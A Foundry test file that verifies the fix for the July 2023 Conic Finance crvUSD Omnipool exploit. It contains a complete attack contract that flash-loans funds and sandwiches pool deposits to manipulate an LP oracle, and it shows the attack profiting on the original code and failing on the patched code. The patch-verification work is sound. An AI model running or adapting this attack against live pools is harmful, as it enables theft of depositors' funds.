// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Conic Finance crvUSD Omnipool exploit (July 2023).
//
// The fix (patch/fix.diff) is in CurveLPOracleV2 (0x7b528b4f...), the oracle that prices the
// Omnipool's Curve LP tokens. Before pricing an LP token it runs CurvePoolUtils.ensurePoolBalanced(),
// which compares the pool's spot rate (get_dy of one unit) with the oracle rate. The original check
// allowed a 2% gap; the patch allows 30 bps plus 3x the pool's swap fee, as Conic shipped it
// (ConicFinance/protocol commit 7a66d26ef8). patch/runtime/<address>.hex is the patched source compiled
// with the on-chain contract's exact settings (immutables carried over) by crypto-training's
// scripts/build-poc-patch.mjs; it is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-07-Conic02_exp --match-path test/Conic02_patch.sol -vv

interface IConicPool {
    function deposit(uint256 underlyingAmount, uint256 minLpReceived, bool stake) external returns (uint256);
    function withdraw(uint256 conicLpAmount, uint256 minUnderlyingReceived) external returns (uint256);
    function totalUnderlying() external view returns (uint256);
    function exchangeRate() external view returns (uint256);
}

interface IcrvUSDController {
    function create_loan(uint256 collateral, uint256 debt, uint256 N) external payable;
    function repay(uint256 _d_debt, address _for, int256 max_active_band, bool use_eth) external;
}

interface ICurveLPOracle {
    function getUSDPrice(address token) external view returns (uint256);
}

interface ICurveFee {
    function fee() external view returns (uint256);
}

IERC20 constant K_WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20 constant K_USDT = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
IERC20 constant K_USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IERC20 constant K_crvUSD = IERC20(0xf939E0A03FB07F59A73314E73794Be0E57ac1b4E);
IERC20 constant K_cncCRVUSD = IERC20(0xB569bD86ba2429fd2D8D288b40f17EBe1d0f478f);
IConicPool constant K_ConicPool = IConicPool(0x369cBC5C6f139B1132D3B91B87241B37Fc5B971f);
IcrvUSDController constant K_crvUSDController = IcrvUSDController(0xA920De414eA4Ab66b97dA1bFE9e6EcA7d4219635);
ICurvePool constant K_crvUSD_USDT_Pool = ICurvePool(0x390f3595bCa2Df7d23783dFd126427CCeb997BF4);
ICurvePool constant K_crvUSD_USDC_Pool = ICurvePool(0x4DEcE678ceceb27446b35C672dC7d61F30bAD69E);
IBalancerVault constant K_Balancer = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

/// The attack from test/Conic02_exp.sol (inline in the original test), moved into its own
/// contract so it can run against both versions. Same calls, same amounts.
contract Conic02Attacker {
    function run() external {
        K_USDC.approve(address(K_crvUSD_USDC_Pool), type(uint256).max);
        address(K_USDT).call(
            abi.encodeWithSignature("approve(address,uint256)", address(K_crvUSD_USDT_Pool), type(uint256).max)
        );
        K_WETH.approve(address(K_crvUSDController), type(uint256).max);
        K_crvUSD.approve(address(K_crvUSDController), type(uint256).max);
        K_crvUSD.approve(address(K_crvUSD_USDC_Pool), type(uint256).max);
        K_crvUSD.approve(address(K_crvUSD_USDT_Pool), type(uint256).max);
        K_crvUSD.approve(address(K_ConicPool), type(uint256).max);

        address[] memory tokens = new address[](3);
        tokens[0] = address(K_USDC);
        tokens[1] = address(K_WETH);
        tokens[2] = address(K_USDT);
        uint256[] memory amounts = new uint256[](3);
        amounts[0] = 12_000_000 * 1e6;
        amounts[1] = 80_000 ether;
        amounts[2] = 9_000_000 * 1e6;
        K_Balancer.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(
        address[] memory,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory
    ) external {
        K_crvUSDController.create_loan(80_000 ether, 93_000_000 ether, 10);

        crvUSDToUSDCAndUSDT(19_000_000 ether, 27_000_000 ether);
        K_ConicPool.deposit(K_crvUSD.balanceOf(address(this)), 0, false);
        USDCAndUSDTTocrvUSD(K_USDC.balanceOf(address(this)), K_USDT.balanceOf(address(this)));
        K_ConicPool.withdraw(K_cncCRVUSD.balanceOf(address(this)), 0);

        sandWich();
        sandWich();
        sandWich();

        K_crvUSD_USDT_Pool.exchange(1, 0, 9_000_000 ether, 0);
        K_crvUSD_USDC_Pool.exchange(1, 0, 12_000_000 ether, 0);
        K_USDC.transfer(address(K_Balancer), amounts[0] + feeAmounts[0]);
        address(K_USDT).call(
            abi.encodeWithSignature("transfer(address,uint256)", address(K_Balancer), amounts[2] + feeAmounts[2])
        );

        K_crvUSD_USDT_Pool.exchange(0, 1, K_USDT.balanceOf(address(this)), 0);
        K_crvUSD_USDC_Pool.exchange(0, 1, K_USDC.balanceOf(address(this)), 0);
        K_crvUSDController.repay(93_000_000 ether, address(this), int256(2 ** 255 - 1), false);
        K_WETH.transfer(address(K_Balancer), amounts[1]);
    }

    function crvUSDToUSDCAndUSDT(uint256 swapAmount1, uint256 swapAmount2) internal {
        K_crvUSD_USDT_Pool.exchange(1, 0, swapAmount1, 0);
        K_crvUSD_USDC_Pool.exchange(1, 0, swapAmount2, 0);
    }

    function USDCAndUSDTTocrvUSD(uint256 swapAmount1, uint256 swapAmount2) internal {
        K_crvUSD_USDC_Pool.exchange(0, 1, swapAmount1, 0);
        K_crvUSD_USDT_Pool.exchange(0, 1, swapAmount2, 0);
    }

    function sandWich() internal {
        crvUSDToUSDCAndUSDT(28_000_000 ether, 39_000_000 ether);
        K_ConicPool.deposit(K_crvUSD.balanceOf(address(this)), 0, false);
        USDCAndUSDTTocrvUSD(K_USDC.balanceOf(address(this)), K_USDT.balanceOf(address(this)));
        K_ConicPool.withdraw(K_cncCRVUSD.balanceOf(address(this)), 0);
    }
}

contract Conic02PatchTest is Test {
    address constant CURVE_LP_ORACLE = 0x7b528B4Fd3E9f6b1701817C83f2CcB16496Ba03e;
    string constant PATCHED_RUNTIME = "patch/runtime/0x7b528b4fd3e9f6b1701817c83f2ccb16496ba03e.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_743_470);
        vm.label(CURVE_LP_ORACLE, "CurveLPOracleV2");
        vm.label(address(K_ConicPool), "ConicPool");
        vm.label(address(K_crvUSD), "crvUSD");
        vm.label(address(K_crvUSD_USDT_Pool), "crvUSD_USDT_Pool");
        vm.label(address(K_crvUSD_USDC_Pool), "crvUSD_USDC_Pool");
    }

    function _applyPatch() internal {
        vm.etch(CURVE_LP_ORACLE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (Conic02Attacker) {
        return new Conic02Attacker{salt: bytes32(uint256(0xC0)) }();
    }

    /// Control: on the original oracle the deposit/withdraw sandwich nets ~23,990 crvUSD.
    function test_vulnerable_sandwichProfits() public {
        Conic02Attacker attacker = _newAttacker();
        uint256 lpSupplyBefore = K_cncCRVUSD.totalSupply();
        attacker.run();
        uint256 profit = K_crvUSD.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker crvUSD profit", profit, 18);
        assertGt(profit, 23_000 ether, "sandwich should profit on the original oracle");
        assertEq(K_cncCRVUSD.totalSupply(), lpSupplyBefore, "attacker burned all the LP it minted");
    }

    /// Patched oracle: the first deposit after the pool skew reverts, the flash loan unwinds,
    /// and the Omnipool's depositors keep everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        Conic02Attacker attacker = _newAttacker();
        uint256 underlyingBefore = K_ConicPool.totalUnderlying();
        uint256 rateBefore = K_ConicPool.exchangeRate();
        uint256 lpSupplyBefore = K_cncCRVUSD.totalSupply();
        emit log_named_decimal_uint("crvUSD/USDT pool fee (1e10 = 100%)", ICurveFee(address(K_crvUSD_USDT_Pool)).fee(), 0);
        emit log_named_decimal_uint("crvUSD/USDC pool fee (1e10 = 100%)", ICurveFee(address(K_crvUSD_USDC_Pool)).fee(), 0);

        vm.expectRevert(bytes("pool is not balanced"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker crvUSD", K_crvUSD.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: Omnipool totalUnderlying", K_ConicPool.totalUnderlying(), 18);
        assertEq(K_crvUSD.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(K_ConicPool.totalUnderlying(), underlyingBefore, "Omnipool keeps its crvUSD");
        assertEq(K_ConicPool.exchangeRate(), rateBefore, "LP exchange rate unchanged");
        assertEq(K_cncCRVUSD.totalSupply(), lpSupplyBefore, "no LP minted");
    }

    /// The tightened check still lets the attack's own first move be measured: after the
    /// 19M/27M crvUSD dump the crvUSD/USDT pool's spot rate is outside 30 bps + 3x fee,
    /// so pricing its LP token reverts, while the same read at the fork-block state succeeds.
    function test_patched_oracleRejectsSkewedPoolOnly() public {
        _applyPatch();
        ICurveLPOracle oracle = ICurveLPOracle(CURVE_LP_ORACLE);
        uint256 price = oracle.getUSDPrice(address(K_crvUSD_USDT_Pool));
        emit log_named_decimal_uint("patched: crvUSD/USDT LP price at fork block (USD)", price, 18);
        assertApproxEqRel(price, 1e18, 0.01e18, "balanced pool still priced");

        address whale = makeAddr("whale");
        deal(address(K_crvUSD), whale, 19_000_000 ether);
        vm.startPrank(whale);
        K_crvUSD.approve(address(K_crvUSD_USDT_Pool), type(uint256).max);
        K_crvUSD_USDT_Pool.exchange(1, 0, 19_000_000 ether, 0);
        vm.stopPrank();

        vm.expectRevert(bytes("pool is not balanced"));
        oracle.getUSDPrice(address(K_crvUSD_USDT_Pool));
    }

    /// The patch keeps the Omnipool usable: an honest deposit mints LP at the current rate and
    /// withdrawing it returns the crvUSD (minus Curve's swap fees and rounding).
    function test_patched_depositAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 100_000 ether;
        deal(address(K_crvUSD), alice, amount);

        vm.startPrank(alice);
        K_crvUSD.approve(address(K_ConicPool), amount);
        uint256 lp = K_ConicPool.deposit(amount, 0, false);
        assertGt(lp, 0, "LP minted");
        assertEq(K_cncCRVUSD.balanceOf(alice), lp, "alice holds the LP");
        uint256 out = K_ConicPool.withdraw(lp, 0);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice deposited crvUSD", amount, 18);
        emit log_named_decimal_uint("patched: alice LP minted", lp, 18);
        emit log_named_decimal_uint("patched: alice withdrew crvUSD", out, 18);
        assertEq(K_crvUSD.balanceOf(alice), out, "withdrawal paid out");
        assertApproxEqRel(out, amount, 0.005e18, "round trip returns ~all of the deposit");
    }
}
